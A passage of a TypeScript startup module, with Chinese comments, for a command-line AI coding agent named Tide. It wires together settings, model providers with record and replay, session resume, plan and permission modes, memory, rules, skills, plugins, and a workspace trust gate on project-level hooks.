/**
 * 启动装配 —— 把各层接起来
 *
 * 这是唯一知道「谁依赖谁」的地方。各层之间只通过接口相认：
 *   界面 ←(UiPort)→ 核心 ←(ToolRegistry)→ 工具 ←(PermissionEngine)→ 权限
 */

/**
 * 第 12 项：压缩时最多重读这么多个文件。
 * 真正的闸是 `buildPostCompactionContext` 里那 2 万字符的预算——
 * 这条只是免得为了 2 万字符去读 50 个文件。
 */
const MAX_REREAD_FILES = 10;


import { spawnSync } from "node:child_process";
import { ErrorKind, TideError } from "../errors.ts";
import { log, configureLogger, LogLevel } from "../log/logger.ts";
import { loadSettings, resolveModel, type Settings } from "../config/settings.ts";
import { resolveApiKey } from "../config/credentials.ts";
import { patchUserSettings, tableOf } from "../config/settings-write.ts";
import { Conversation } from "../core/conversation.ts";
import { RecordType, SessionStore } from "../core/session-store.ts";
import { CheckpointStore } from "../checkpoint/checkpoint.ts";
import { CommandRegistry } from "../commands/commands.ts";
import { makeRewindCommand } from "../commands/rewind.ts";
import { makeFlushCommand, makeMemoryCommand } from "../commands/memory.ts";
import { makeGoalCommand } from "../commands/goal.ts";
import { makeInitCommand } from "../commands/init.ts";
import {
  makeClearCommand,
  makeCompactCommand,
  makeContextCommand,
  makeExitCommand,
  makeHelpCommand,
  makePlanCommand,
} from "../commands/builtin.ts";
import { makeResumeCommand } from "../commands/resume.ts";
import { GoalTracker } from "../goal/goal.ts";
import { VerificationPipeline } from "../goal/pipeline.ts";
import { memoryPaths, readIndexPage } from "../memory/store.ts";
import { MemoryWriteGuard } from "../memory/guard.ts";
import { MemoryRecall } from "../memory/recall.ts";
import { MemoryExtractor } from "../memory/extract.ts";
import { MemoryOrganizer } from "../memory/organize.ts";
import { ALL_FEATURES_OFF } from "../prompt/context.ts";
import { discoverRules, levelsBetween, renderRules } from "../rules/discover.ts";
import { buildProjectRulesReminder } from "../rules/reminder.ts";
import { discoverSkills, reloadSkills } from "../skills/load.ts";
import { SkillRegistry } from "../skills/registry.ts";
import { buildSkillListing, budgetWarning } from "../skills/budget.ts";
import { buildSkillCommands, SKILL_COMMAND_GROUP } from "../skills/skill-command.ts";
import { makeSkillsCommand } from "../skills/skills-command.ts";
import { trustedSkillScopes } from "../skills/skill-tool.ts";
import { neverFiredWarnings, parseHooks, type CompiledHook } from "../hooks/config.ts";
import { HookDispatcher } from "../hooks/dispatcher.ts";
import { HookEvent } from "../hooks/events.ts";
import { makeHooksCommand } from "../hooks/hooks-command.ts";
import { enabledServers, loadMcpConfig, McpScope } from "../mcp/config.ts";
import { McpManager } from "../mcp/manager.ts";
import { McpRevealState } from "../mcp/tools.ts";
import { describeSkip, registerMcpTools, type McpSkip } from "../mcp/register.ts";
import { makeMcpCommand } from "../mcp/mcp-command.ts";
import { buildMcpPromptCommands } from "../mcp/prompt-commands.ts";
import { TrustStore, type TrustBlock } from "../trust/trust.ts";
import { makeTrustCommand, trustHint } from "../trust/trust-command.ts";
import { discoverPlugins, pluginCodeAllowed, readPluginHooks } from "../plugins/plugins.ts";
import { makePluginsCommand } from "../plugins/plugins-command.ts";
import { discoverAgents, GENERAL_AGENT } from "../subagent/definition.ts";
import { allAgents } from "../subagent/spawn-tool.ts";
import {
  runSubagent,
  SpawnContext,
  type SubagentDeps,
  type SubagentRecord,
} from "../subagent/runner.ts";
// 第 61 项：git 隔离副本。
import {
  collectWorktreeDiff,
  createWorktree,
  removeWorktree,
  worktreesDir,
} from "../subagent/worktree.ts";
import { PlanState } from "../plan/state.ts";
import { SkillScope } from "../skills/types.ts";
import { InjectionSource } from "../core/message.ts";
import { PlanModeTracker } from "../plan/state.ts";
import { PlanCoordinator } from "../plan/coordinator.ts";
import { planFilePath } from "../plan/plan-file.ts";
import { buildApprovalPicker, type PlanApprovalRequest } from "../commands/plan-approval.ts";
import {
  buildAskUserPicker,
  type AskQuestion,
  type AskResult,
} from "../commands/ask-user-panel.ts";
import type { PlanApproval } from "../tools/plan-tools.ts";
import { PermissionMode,
  PERMISSION_MODE_LABEL,
} from "../core/port.ts";
import type {
  PermissionRequest,
  PermissionDecision as PermissionDecisionValue,
} from "../core/port.ts";
import { paths, projectSlug, VERSION } from "../paths.ts";
import { basename, join } from "node:path";
import { bannerLines } from "../ui/banner.ts";
import { existsSync, mkdirSync, writeFileSync, statSync } from "node:fs";
import { TodoStore } from "../todo/store.ts";
import { AgentLoop } from "../core/agent-loop.ts";
import { JUDGE_OUTPUT_CONTRACT, parseJudgeVerdict } from "../model/judge.ts";
import { OpenAiCompatibleProvider } from "../model/openai-provider.ts";
import {
  RecordingProvider,
  fallbackCassettePath,
  loadCassette,
} from "../model/recording-provider.ts";
// 第 125 项②的回放侧：`TIDE_REPLAY` 用它顶替真 provider（见下面那段长注释）。
import { ScriptedProvider } from "../model/scripted-provider.ts";
import type { ModelProvider } from "../model/provider.ts";
import { createRegistry } from "../tools/index.ts";
import { rereadRecentFiles } from "../tools/file-state.ts";
import { BackgroundTasks } from "../background/tasks.ts";
// 第 116 项：缓存破坏归因。
import { CacheGuard } from "../model/cache-guard.ts";
import type { ToolContext } from "../core/tool-registry.ts";
import { buildSystemMessage, todayString } from "../prompt/main.ts";
import {
  PermissionEngine,
  Verdict,
  parseAdditionalDirectories,
  parseRulesFromSettings,
} from "../permission/engine.ts";
import type { PermissionRule } from "../permission/rules.ts";
import { runInkUi, type RunningUi, type RunUiOptions } from "../ui/run.ts";
import { makeModelCommand } from "../commands/model.ts";
import {
  applyModelSwitch,
  rebuildAfterKeyChange,
  type ModelSwitchDeps,
} from "./model-switch.ts";
import { makeKeyCommand } from "../commands/key.ts";
import { makePasteCommand } from "../commands/paste.ts";
import { makeSubagentCommand } from "../commands/subagent.ts";
import { makeProviderCommand } from "../commands/provider.ts";
import { makeAddModelCommand } from "../commands/add-model.ts";
import { makeResetCommand } from "../commands/reset.ts";
import { ActiveModel } from "../model/active-model.ts";
import { PasteStore, findDamagedChip } from "../input/paste.ts";
// 第 83 项：粘贴图片存盘 + 芯片。
import { ImageStore, imagePlaceholder, findDamagedImageChip } from "../input/paste-image.ts";
import { readClipboardImage, readClipboardText } from "../input/clipboard.ts";
import { runPasteChain, type ClipboardPaste } from "../input/paste-chain.ts";
import { detectMediaKind, imageMediaType, MediaKind, MAX_IMAGE_BYTES } from "../tools/file-media.ts";
import { InputHistory } from "../input/history.ts";
import { expandMentions } from "../input/mentions.ts";
import { ExitCode, runHeadlessUi, type HeadlessRequest } from "./headless.ts";
import type { ToolFilter } from "../tools/define.ts";
import { parseCheckConfig, runCheckCommand } from "../tools/check-command.ts";
import { needsOnboarding, runOnboarding } from "./onboarding.ts";
import { buildExternalChangeReminder } from "./reminders.ts";

/**
 * 建一个 provider。
 *
 * 🔴 第 229 项：**先过 `resolveModel`**——"走账号还是老的扁平写法"那件事
 * 只在那里判一次，这里拿到的已经是确定形态（`baseUrl` 一定有、知道密钥归谁）。
 * 密钥按 `keyOwner` 找：走账号就是账号名（同账号的模型共用一把），
 * 老写法就是别名本身（照常兼容）。
 */
function buildProvider(alias: string, settings: Settings): ModelProvider {
  const resolved = resolveModel(alias, settings);
  const apiKey = resolveApiKey(resolved.keyOwner, resolved.raw);
  return new OpenAiCompatibleProvider({ alias, config: resolved, apiKey });
}

/**
 * 第 163 项那三个旗标的内部形态。
 *
 * 三者语义**互不相同**，所以不是一个可选字段能表达的：
 *   `resume`   精确接上指定 id 的会话
 *   `continue` 接上当前目录最近聊过的
 *   `new`      新开；带 `id` 时就是「只用于新建指定 ID」那一档
 */
export type SessionStartup =
  | { mode: "resume"; id: string }
  | { mode: "continue" }
  | { mode: "new"; id?: string };

export interface StartOptions {
  cwd: string;
  /** 第 163 项：这次要接哪个会话。不传等于新开一个。 */
  session?: SessionStartup;
  /**
   * 第 86 项：给了它就走**程序化调用**——不起 Ink 界面，跑完一次就退。
   *
   * 🔴 装配（下面那六百行）**两条路完全共用**，只有"起哪个前端"那一步分叉。
   * 这个文件是"唯一知道谁依赖谁的地方"，多一份装配就等于多一份会走样的真相。
   */
  headless?: HeadlessRequest;
  /** 第 86 项：命令行传进来的权限规则（`--allow` / `--deny`）。 */
  cliPermissionRules?: PermissionRule[];
  /** 第 86 项：工具白名单／黑名单。 */
  toolFilter?: ToolFilter;
  /**
   * 本地网页控制台（src/web/ui.ts）替代 Ink 的装配口。
   * 给了它就不要求 stdout 是 TTY；其余启动路径、AgentLoop、权限和工具一条都不分叉。
   */
  uiFactory?: (options: RunUiOptions) => RunningUi;
}

/** 恢复一个会话；`new` 档返回 undefined（由调用方去 create）。 */
function resumeSession(
  startup: SessionStartup,
  workspaceRoot: string,
): ReturnType<typeof SessionStore.load> | undefined {
  if (startup.mode === "new") return undefined;
  if (startup.mode === "resume") {
    return SessionStore.load(SessionStore.resolveId(workspaceRoot, startup.id));
  }
  const { latest, unreadable } = SessionStore.latestFor(workspaceRoot);
  /**
   * 🔴 Fail loud：有存档读不了就得说，**而且要在"已接上会话"之前说**。
   *
   * 读不了的那个很可能正是最新的那一份——也就是用户真正想接的那个。
   * 不说的话表现是"接上了会话"，而接的是**第二新**的那个：
   * 你以为在续昨天那半截活，其实在前天的对话里。全程没有任何报错。
   */
  if (unreadable.length > 0) {
    process.stderr.write(
      `⚠️ 有 ${unreadable.length} 个存档读不了，已跳过：${unreadable.join("、")}\n` +
        `   如果你要接的正是其中之一，先看看它是不是被占用或者权限不对。\n`,
    );
  }
  if (latest === undefined) {
    /**
     * 🔴 Fail loud：`--continue` 找不到会话时**不许悄悄新开一个**。
     *
     * 静默降级的后果是你以为接上了昨天那半截活，实际在空白对话里继续说
     * "接着刚才那个改"——模型不知道你在说什么，而你要过好几轮才反应过来。
     */
    throw new TideError(ErrorKind.NotFound, "这个目录下还没有任何会话，没得接", {
      guidance: "直接敲 `tide` 新开一个；或者换个目录再用 --continue。",
    });
  }
  return SessionStore.load(latest.file);
}

export async function startInteractive(options: StartOptions): Promise<number> {
  const headless = options.headless;

  // 🔴 非 TTY 下 Ink 不做全屏渲染，界面会**静默什么都不显示**——
  // 对着空屏幕不知道发生了什么是最难受的失败方式。这里明确报出来并指路。
  // （冒烟测试就是在这上面栽的，见 scripts/smoke.mjs。）
  //
  // 程序化调用**不受这条限制**：它本来就是给管道和脚本用的，没有 TTY 是常态。
  if (headless === undefined && options.uiFactory === undefined && !process.stdout.isTTY) {
    process.stderr.write(
      [
        "✗ 当前不是交互终端（输出被重定向或管道接走了），交互界面起不来。",
        "",
        "  想要交互界面：直接在终端里敲 `tide`，别接管道。",
        "  想在脚本里用：`tide -p \"你的问题\"`（第 86 项，程序化调用）。",
        "  只想看配置对不对：`tide doctor`。",
        "",
      ].join("\n"),
    );
    return 65; // EX_DATAERR
  }

  /**
   * 🔴 P1-f：**`--cwd` 曾经只被认了一半。**
   *
   * `loadSettings` 收了它，可规则发现、技能的 `paths` 条件、MCP 那几处
   * 全都直接用 `process.cwd()`——于是 `tide --cwd 别的项目` 会读**这个**项目的
   * 配置层级、却按**当前 shell 所在目录**判规则和技能条件，全程静默。
   * 而 `scripts/smoke.mjs` 恰恰是用 `--cwd` 跑的。
   *
   * 收成一个变量，下面所有"当前目录"一律用它。**别再直接写 `process.cwd()`。**
   */
  const currentDir = options.cwd ?? process.cwd();

  /**
   * 🔴 **`--cwd` 指了个不存在的目录要当场说**（第 222 项）。
   *
   * `tide --cwd C:\typo` 原来一路静默：`findWorkspaceRoot` 对不存在的路径
   * 一直往上扫到盘根，两趟都找不到，最后把这个**不存在的目录**当成工作区根。
   * 后果是项目配置、项目规则、技能条件**全部读不到**（一声不吭），
   * 会话存档按一个假 slug 落盘，一直要到第一次跑命令才 ENOENT。
   *
   * 和这个文件里 P1-f 那段防的是同一类事：静默用错目录。
   */
  if (options.cwd !== undefined && !existsSync(options.cwd)) {
    process.stderr.write(
      [
        `✗ --cwd 指的目录不存在：${options.cwd}`,
        "",
        "  路径打错了会一路静默：项目配置、项目规则、技能条件全都读不到，",
        "  而会话存档会按一个不存在的目录落盘。所以这里直接停下。",
        "",
      ].join("\n"),
    );
    /**
     * 🔴 用 `ExitCode.DataError`（65），**不要写裸的 66**。
     *
     * 第一版写的是 `return 66; // EX_NOINPUT`——而 `headless.ts` 的
     * `ExitCode.SchemaViolation` 就是 66（第 124 项：输出没按结构说明成型）。
     * 同一个进程的退出码会有两个含义，而 66 恰恰是脚本最需要能分辨的那一类。
     * 走枚举才看得见这种撞车；裸数字那边什么都看不出来。
     *
     * 65 的语义（「输入／环境不对」）正好就是这件事，
     * 上面那条「不是交互终端」用的也是它。
     */
    return ExitCode.DataError;
  }

  let loaded = loadSettings({ cwd: options.cwd });

  // 🔴 程序化调用里**不许起首启向导**：向导要人一步步填，脚本里没人，
  // 结果会是进程挂在那儿等输入。如实报错并指路才是对的。
  if (headless !== undefined && needsOnboarding(loaded.settings)) {
    process.stderr.write(
      [
        "✗ 还没配好模型，程序化调用跑不起来。",
        "",
        "  先在终端里敲一次 `tide`（会走配置向导），或者 `tide setup`。",
        "  想看现在缺什么：`tide doctor`。",
        "",
      ].join("\n"),
    );
    return 65; // EX_DATAERR
  }

  // 第 97 项：一个模型都没配就先走首启向导。
  if (needsOnboarding(loaded.settings)) {
    if (options.uiFactory !== undefined) {
      throw new TideError(
        ErrorKind.Configuration,
        "Tide 还没有配置模型，暂时不能启动网页端。",
        { guidance: "请先在终端运行 `tide setup` 完成模型和 API key 配置，再回来启动 `tide web`。" },
      );
    }
    const result = await runOnboarding(loaded.workspaceRoot);
    if (!result.completed) return 1;
    loaded = loadSettings({ cwd: options.cwd });
    if (needsOnboarding(loaded.settings)) {
      process.stderr.write("配置好像还是不完整，跑一下 `tide doctor` 看看。\n");
      return 1;
    }
  }

  const { settings, workspaceRoot } = loaded;
  configureLogger({ minLevel: (settings.logLevel ?? "info") as LogLevel });

  const defaultAlias = settings.defaultModel;
  if (defaultAlias === undefined) {
    throw new TideError(ErrorKind.Configuration, "没有指定 defaultModel");
  }
  let initialProvider = buildProvider(defaultAlias, settings);
  /**
   * 第 125 项②：`TIDE_RECORD=<路径>` 时把主 provider 包一层，边跑边录。
   *
   * 环境变量而不是配置项：录制是**开发期一次性动作**，不是长期设置。
   * 放进配置文件的话迟早有人忘了关，然后每次会话都往磁盘写磁带。
   */
  const recordTo = process.env["TIDE_RECORD"];
  /**
   * 第 125 项②的**另一半**：`TIDE_REPLAY=<磁带路径>` 时**用磁带顶替真 provider**。
   *
   * 原来只有"录"没有"放"：`ScriptedProvider` 只能在进程内 `new` 出来，
   * 而 `tide -p` 的完整成功路径**只能子进程测**（`cli.ts` 文件底部直接跑 `main()`，坑 26）。
   * 于是那条路一直没有端到端测试——决策原文说"没有它，任何改动都得真花钱调一次模型才能验证"，
   * 而缺了这个口子，磁带录出来也喂不进真实入口。
   *
   * 🔴 **和 `TIDE_RECORD` 互斥，同时设当场报错**：拿磁带喂给录制器，
   * 录下来的是磁带自己的回声，不是真实交互——而它会**覆盖掉**花钱录来的那一盘。
   *
   * ⚠️ 回放只顶替**模型那一侧**。工具照样真跑（权限闸、文件读写一个都不少），
   * 所以工具结果和录制当时不一定一样，而 `ScriptedProvider` 按调用次序发牌、不看请求内容。
   * 这正是它能测"接线对不对"的原因，但**别拿它当"模型行为"的测试**。
   */
  const replayFrom = process.env["TIDE_REPLAY"];
  if (replayFrom !== undefined && replayFrom.trim() !== "") {
    if (recordTo !== undefined && recordTo.trim() !== "") {
      throw new TideError(
        ErrorKind.Configuration,
        "TIDE_RECORD 和 TIDE_REPLAY 不能同时设。",
        {
          guidance:
            "回放时再录，录下来的是磁带自己的回声，而且会覆盖掉那盘花钱录来的磁带。只留一个。",
        },
      );
    }
    initialProvider = new ScriptedProvider({
      alias: defaultAlias,
      // 🔴 配置沿用真实解析出来的那份（窗口、视觉、模型名）——
      // 换成 `ScriptedProvider` 的缺省值，压缩线和视觉判断就全跟着变了。
      config: initialProvider.config,
      scripts: loadCassette(replayFrom.trim()).scripts,
    });
  }
  /**
   * 🔴 **录制器只造一个，之后换模型是换它里面那个**（见 `swapInner` 的注释）。
   * 留着这个引用就是为了那件事——`applyModelSwitch` 拿到的 `buildProvider`
   * 要经过它，否则 `/model` 之后**静默停录**（2026-08-01 全量 review 查出）。
   */
  const recorder =
    recordTo !== undefined && recordTo.trim() !== ""
      ? new RecordingProvider(initialProvider, recordTo.trim())
      : undefined;
  if (recorder !== undefined) initialProvider = recorder;
  /** 造一个 provider，并保证它仍在录制链上。**换模型必须走这个，别直接调 `buildProvider`。** */
  const buildRecordedProvider = (alias: string): ModelProvider => {
    const next = buildProvider(alias, settings);
    if (recorder === undefined) return next;
    recorder.swapInner(next);
    return recorder;
  };
  /**
   * 🔴 第 230 项：**「当前是哪个模型」的唯一一份状态**。
   *
   * 它自己实现 `ModelProvider`，所以下面凡是拿 provider 的地方拿到的都是它；
   * `/model` 换模型时只动这一个对象，窗口大小、能不能看图、状态栏上的名字
   * **全都自动跟上**（它们都是从这上面实时读的）。
   * 详见 `model/active-model.ts` 的文件头。
   */
  const active = new ActiveModel(initialProvider);
  /**
   * 第 7.2 项的备用模型。
   *
   * 🔴 **回放时它也必须走磁带**（2026-08-04 补的）。
   *
   * 这里原来无条件 `buildProvider`——那是个**真** provider。于是 `TIDE_REPLAY` 下
   * 只要配了 `fallbackModel`，连续过载一触发换备用模型，**就真打网络了**，
   * 而"离线、免费、可重复"正是回放的全部意义。
   *
   * ⚠️ 这是**我自己引入 `TIDE_REPLAY` 时留的洞**，形状和 2026-08-01 全量 review
   * 查出的那条一模一样（`/model` 换模型走裸 `buildProvider` → `TIDE_RECORD` 静默停录）。
   * **同一个装配点上，第二次栽在"某条路绕过了包装层"。**
   *
   * 一盘磁带 = 一个 provider 收到的那串流，所以备用模型要**自己一盘**（`TIDE_REPLAY_FALLBACK`）。
   * 没给就**不启用备用模型**，并在开场那条提示里说出来——
   * 悄悄少一条降级路径，会让人以为"回放里没换备用模型"＝"生产上也不会换"。
   */
  const replayFallbackFrom = process.env["TIDE_REPLAY_FALLBACK"];
  const replaying = replayFrom !== undefined && replayFrom.trim() !== "";
  /**
   * 🔴 **第 252 项：录制侧也要包住备用模型**（2026-08-04 补的）。
   *
   * 上面那段说的是**回放**侧的洞，录制侧还留着**对称的另一个**：
   * 这里原来是裸的 `buildProvider`，于是 `TIDE_RECORD` 途中一旦触发换备用模型，
   * **那一侧的交互静默丢掉**——磁带看起来录完了，缺的恰恰是最值得回放的那一段
   * （文件头写着「错误路径才是最值得回放的：撤回、重试、换备用模型这些逻辑只有出错时才走到」）。
   *
   * **同一个装配点上的第三次**「某条路绕过了包装层」。前两次：`/model` 换模型走裸
   * `buildProvider` → 静默停录（08-01 查出）；回放时备用模型真打网络（08-04 查出）。
   *
   * 落法和回放侧对称：**备用模型自己一盘**。没给 `TIDE_RECORD_FALLBACK` 就按主磁带
   * 派生一个（`<主磁带>.fallback.json`），并在开场提示里说出来——
   * 「没给就不录」等于把静默丢失原样留着。
   */
  const recordFallbackTo =
    recorder === undefined
      ? undefined
      : (() => {
          const explicit = process.env["TIDE_RECORD_FALLBACK"]?.trim();
          return explicit !== undefined && explicit !== ""
            ? explicit
            : fallbackCassettePath((recordTo ?? "").trim());
        })();
  const fallbackProvider = replaying
    ? replayFallbackFrom !== undefined && replayFallbackFrom.trim() !== ""
      ? new ScriptedProvider({
          alias: settings.fallbackModel ?? "备用",
          config: initialProvider.config,
          scripts: loadCassette(replayFallbackFrom.trim()).scripts,
        })
      : undefined
    : settings.fallbackModel && settings.fallbackModel !== defaultAlias
      ? (() => {
          const real = buildProvider(settings.fallbackModel, settings);
          // 🔴 **另造一个录制器**，不能复用主 provider 那个：一盘磁带 = 一个 provider 的流。
          return recordFallbackTo === undefined
            ? real
            : new RecordingProvider(real, recordFallbackTo);
        })()
      : undefined;

  // 🔴 会话要**先建**：计划模式的目录是按会话分的（第 70 项：一个会话一份），
  // 组目录要用它的 id。之前这里建得晚，导致计划文件落到了项目级——
  // 同一个项目开两个会话会共用一份计划，互相覆盖。
  /**
   * 第 163 项：按旗标决定新开还是接上。
   *
   * 🔴 **恢复的是对话，不含权限模式**（2026-07-31 拍的）。
   * 权限模式回默认——上次批过的"一直允许"不该隔一天还静默生效，
   * 那等于绕过"新会话默认不放宽"这道门。这里什么都不用做**正是**该有的行为，
   * 写这段注释是为了让下一个人知道这是**定过的**，不是忘了接。
   */
  const startup = options.session ?? { mode: "new" };
  const restored = resumeSession(startup, workspaceRoot);
  /**
   * 「已接上会话」那条总结**要等检查点建好才能报**（它要说恢复了几个回滚点、
   * 其中几个的快照文件已经没了）。而检查点建在下面几百行处，
   * 所以这里先把数攒着，到那儿一次说清。
   *
   * 🔴 攒着不等于可以忘：坑 20——界面给假的肯定答复比静默忽略更坏，
   * 所以这条总结是**必发**的，别在中间任何一条路上把它漏掉。
   */
  let restoreSummary:
    | { id: string; messages: number; todos: number; subagents: number }
    | undefined;
  const session = restored?.store ?? SessionStore.create(workspaceRoot, startup.mode === "new" ? startup.id : undefined);
  configureLogger({ sessionId: session.id });

  // 第 63 项：记忆**默认开**。配置里显式关掉才关。
  const memoryEnabled = settings.memory !== false;
  const memoryDirs = memoryPaths(workspaceRoot);
  // 🔴 目录页整个会话只读一次（第 16 项铁律②③：注入过的不许中途换）。
  const memoryIndex = memoryEnabled ? readIndexPage(memoryDirs.projectDir) : undefined;

  // 第 82 + 44 项：待办清单。落盘走会话存档（第 46 项：记录都在同一个文件里），
  // 所以 persist 和 onChange 等 session／界面就绪后再接上。
  let persistTodos: ((payload: unknown) => void) | undefined;
  let pushTodos: ((items: readonly import("../todo/store.ts").TodoItem[]) => void) | undefined;
  const todos = new TodoStore({
    persist: (payload) => persistTodos?.(payload),
    onChange: (items) => pushTodos?.(items),
  });

  let loop: AgentLoop | undefined;
  /** 第 215 项：把权限模式推给状态栏。界面就绪后接上。 */
  let pushPermissionModeToUi: ((label: string) => void) | undefined;
  /** 🔴 第 230 项：`/model` 换完模型，状态栏那两格要跟着变。界面起来之后才接上。 */
  let pushModelToUi: ((name: string, contextWindow: number) => void) | undefined;

  // 第 68/70/143 项：计划模式。状态和计划文件都放会话目录（一个会话一份）。
  // 第 70 项：**一个会话一份计划**。目录形状：<项目>/<会话 id>/。
  const sessionDir = join(paths.sessionsDir, projectSlug(workspaceRoot), session.id);
  const planPath = planFilePath(sessionDir);
  /**
   * 🔴 **权限模式的唯一落点**（第 50 项那道硬拦全靠它）。
   *
   * 三件事必须一起做：主循环手里那份、影子变量、状态栏那一格。
   * 提成一份是因为它现在有**两个**推送方——计划模式状态机（下面那行）和
   * `/model` 之类的直接切换——两处各写一遍就是两处各错一遍。
   */
  const applyPermissionMode = (mode: PermissionMode): void => {
    currentPermissionMode = mode;
    loop?.setPermissionMode(mode);
    /**
     * 🔴 第 215 项：状态栏那一格要跟着变。
     * 不推的话，进了计划模式而状态栏还写着"接受编辑"——
     * 界面主动给假消息，比不显示更坏（坑 20）。
     */
    pushPermissionModeToUi?.(PERMISSION_MODE_LABEL[mode]);
  };
  const planTracker = new PlanModeTracker({
    file: join(sessionDir, "plan-mode.json"),
    // 🔴 这根线不接，`/plan` 就只是**嘴上说**进了计划模式（见 `state.ts` 那段注释）。
    onModeChange: applyPermissionMode,
  });
  // 第 183 项：目标。跟计划一样存会话目录，一个会话一份。
  const goals = new GoalTracker(sessionDir);
  // 🔴 第 16 项：日期整个会话只算一次。提成变量是因为怀疑者面板要另搭一份渲染上下文，
  // 两处必须同一个值——否则同一个会话里会出现两个"今天"。
  const today = todayString();
  /** 审批面板由界面弹；这里留一个口子，等界面就绪后接上。 */
  let openApprovalPanel: ((req: PlanApprovalRequest) => Promise<PlanApproval>) | undefined;
  /** 第 18 项「问用户」的面板，同样等界面就绪后接上。 */
  let openAskPanel: ((questions: readonly AskQuestion[]) => Promise<AskResult>) | undefined;
  /**
   * 🔴 第 188 项：子助手要权限时借的那个弹窗口子。等前端就绪后接上。
   *
   * **必须接的是前端那个串行化过的实现**（`ui/run.ts` 里的队列）——
   * 子助手常常一批并行派出去，几个弹窗抢同一个状态位会互相覆盖。
   */
  let askPermissionViaUi:
    | ((request: PermissionRequest) => Promise<PermissionDecisionValue>)
    | undefined;
  /**
   * 当前权限模式的影子——计划模式进出要靠它记住"进来之前是什么"（第 146 项）。
   *
   * 🔴 **开场要问一次状态机**：`Active` 不是瞬态，**重启后原样恢复**（第 143 项）。
   * 写死 `Default` 的话，「接上一个正在计划模式里的会话」就会拿到 `default`，
   * 那道硬拦静默失效——和 `/plan` 那条是同一个 bug 的重启版本。
   */
  let currentPermissionMode: PermissionMode =
    planTracker.requiredMode ?? PermissionMode.Default;

  /**
   * 第 76a–d 项：项目规则文件。
   *
   * 🔴 **在搭渲染上下文之前读**——`features.projectRules` 这个开关要靠"到底有没有
   * 读到规则"来决定。没有规则文件时开关就该是关的，免得提示词里凭空多一段
   * 「按规则文件来」而工作区里根本没有那份文件（第 87 项那个教训：
   * 说明书教的做法百分之百落空，模型只会反复撞同一堵墙）。
   *
   * 🔴 **整个会话只读这一次**（第 16 项铁律② + 第 16.1 项）：中途改了规则文件
   * 当前会话不重读，开新会话才生效。中途访问到**新目录**时补读那里的规则，
   * 走的是 `buildProjectRulesReminder` 那条追加通道，不动这里定下的字节。
   */
  const initialRules = discoverRules({ workspaceRoot, currentDir: currentDir });
  const projectRules = renderRules(initialRules, workspaceRoot);
  /** 已经加载过规则的目录。动态检测靠它去重（绝不重复注入同一份）。 */
  const rulesLoadedDirs = new Set(initialRules.map((rule) => rule.dir));
  for (const dir of levelsBetween(workspaceRoot, currentDir)) rulesLoadedDirs.add(dir);
  const rulesReminder = buildProjectRulesReminder({ workspaceRoot, loaded: rulesLoadedDirs });

  /**
   * 第 56 + 105 + 107 + 108 项：技能。
   *
   * 🔴 **只扫我们自己的两档目录**（`<数据根>/skills/`、`<工作区>/.tide/skills/`）——
   * 不读别的工具的技能目录，维持第 76a 项的独立性立场。
   */
  /**
   * 🔴 第 59 项：**信任双门**。必须在加载任何"会跑代码的东西"之前建起来。
   *
   *   第一道（启用）  项目配置只能贡献三类：外部工具、插件、权限规则
   *   第二道（信任）  贡献了之后，会跑代码的那些还要这个工作区**被授过信任**才真加载
   *
   * 防的是决策原文那两句：「clone 一个仓库，它的配置就把你的行为改掉」、
   * 「它藏个钩子，你一启动就在你机器上执行了」。
   *
   * 纯文本（技能定义、命令、规则文件）**不受这道门管**——那是 "enable ≠ trust" 的分界。
   */
  const trust = new TrustStore();
  const workspaceTrusted = trust.isTrusted(workspaceRoot);
  /** 被信任闸挡下的东西。🔴 必须报出来，静默跳过用户只会以为是 bug。 */
  const trustBlocks: TrustBlock[] = [];

  // 第 88 项：插件。按约定目录发现，清单可选。
  const loadedPlugins = discoverPlugins({ workspaceRoot });

  // 第 62 项：子助手定义。🔴 解析失败的会进 problems，派到它们头上时明确报错，不静默降级。
  const loadedAgents = discoverAgents({ workspaceRoot });

  /** 扫技能的参数。热加载（第 56 项）要用**同一份**，否则两次扫的范围会不一样。 */
  const skillScanOptions = {
    workspaceRoot,
    // 插件里的技能是纯文本，不过信任闸。
    extraDirs: loadedPlugins.plugins
      .filter((p) => p.skillsDir !== undefined)
      .map((p) => ({ dir: p.skillsDir as string, scope: SkillScope.Repo })),
  };
  let loadedSkills = discoverSkills(skillScanOptions);
  const skills = new SkillRegistry({
    workspaceRoot,
    currentDir: currentDir,
    // 第 32 项：内置命令名是保留字，技能不许用裸名顶掉。
    isReservedName: (name) => commands.isReserved(name),
  });
  skills.replaceAll(loadedSkills.skills);

  /**
   * 第 54 + 55 + 170 项：钩子。
   *
   * 来源两处：
   *   ① 用户级配置的 `hooks` 段
   *   ② **用户级技能**自带的 `hooks`（第 105 项那个字段）
   *
   * 🔴 **项目级的一律不收**。第 59 项已经把 `hooks` 挡在"项目配置可贡献的三类"之外，
   * 技能这条路也要一样挡住——否则 clone 一个仓库、它带一个技能、技能带一条钩子，
   * 就等于任意仓库都能在你机器上跑代码。"信任双门"防的正是这个：
   * **enable 只加载纯文本，会跑代码的必须额外授信任**。那道门在第⑥块做，
   * 在它做出来之前，项目级的钩子**一条都不收**，并且明说。
   */
  const hookProblems: string[] = [...loadedPlugins.problems];
  let compiledHooks: CompiledHook[] = [];
  try {
    compiledHooks = parseHooks(settings.hooks, "用户配置");
  } catch (err) {
    // 配置错了不该让 Tide 起不来，但必须显眼地说——钩子配错的典型症状是"安静地不触发"。
    hookProblems.push(err instanceof Error ? err.message : String(err));
  }

  /** 项目级的钩子源：过了信任闸才收。 */
  let blockedHooks = 0;
  const addHooks = (raw: unknown, source: string, needsTrust: boolean): void => {
    if (raw === undefined) return;
    if (needsTrust && !workspaceTrusted) {
      blockedHooks += 1;
      return;
    }
    try {
      compiledHooks.push(...parseHooks(raw, source));
    } catch (err) {
      hookProblems.push(err instanceof Error ? err.message : String(err));
    }
  };

  // 技能自带的钩子（第 105 项那个字段）。用户级的自动收，项目级的要过信任闸。
  for (const skill of loadedSkills.skills) {
    addHooks(skill.hooks, `技能 ${skill.name}`, skill.scope !== "user");
  }
  // 插件带的钩子（第 88 项）。同理：用户级自动，项目级要信任。
  // 🔴 `readPluginHooks` 读不动会抛，而它是在 `addHooks` 的 try 之外求值的——
  // 所以这里必须自己接住，否则一个坏掉的钩子文件会让整个启动流程炸掉。
  for (const plugin of loadedPlugins.plugins) {
    try {
      addHooks(
        readPluginHooks(plugin),
        `插件 ${plugin.name}`,
        !pluginCodeAllowed(plugin, workspaceTrusted),
      );
    } catch (err) {
      hookProblems.push(err instanceof Error ? err.message : String(err));
    }
  }
  if (blockedHooks > 0) trustBlocks.push({ what: "项目级钩子", count: blockedHooks });

  /**
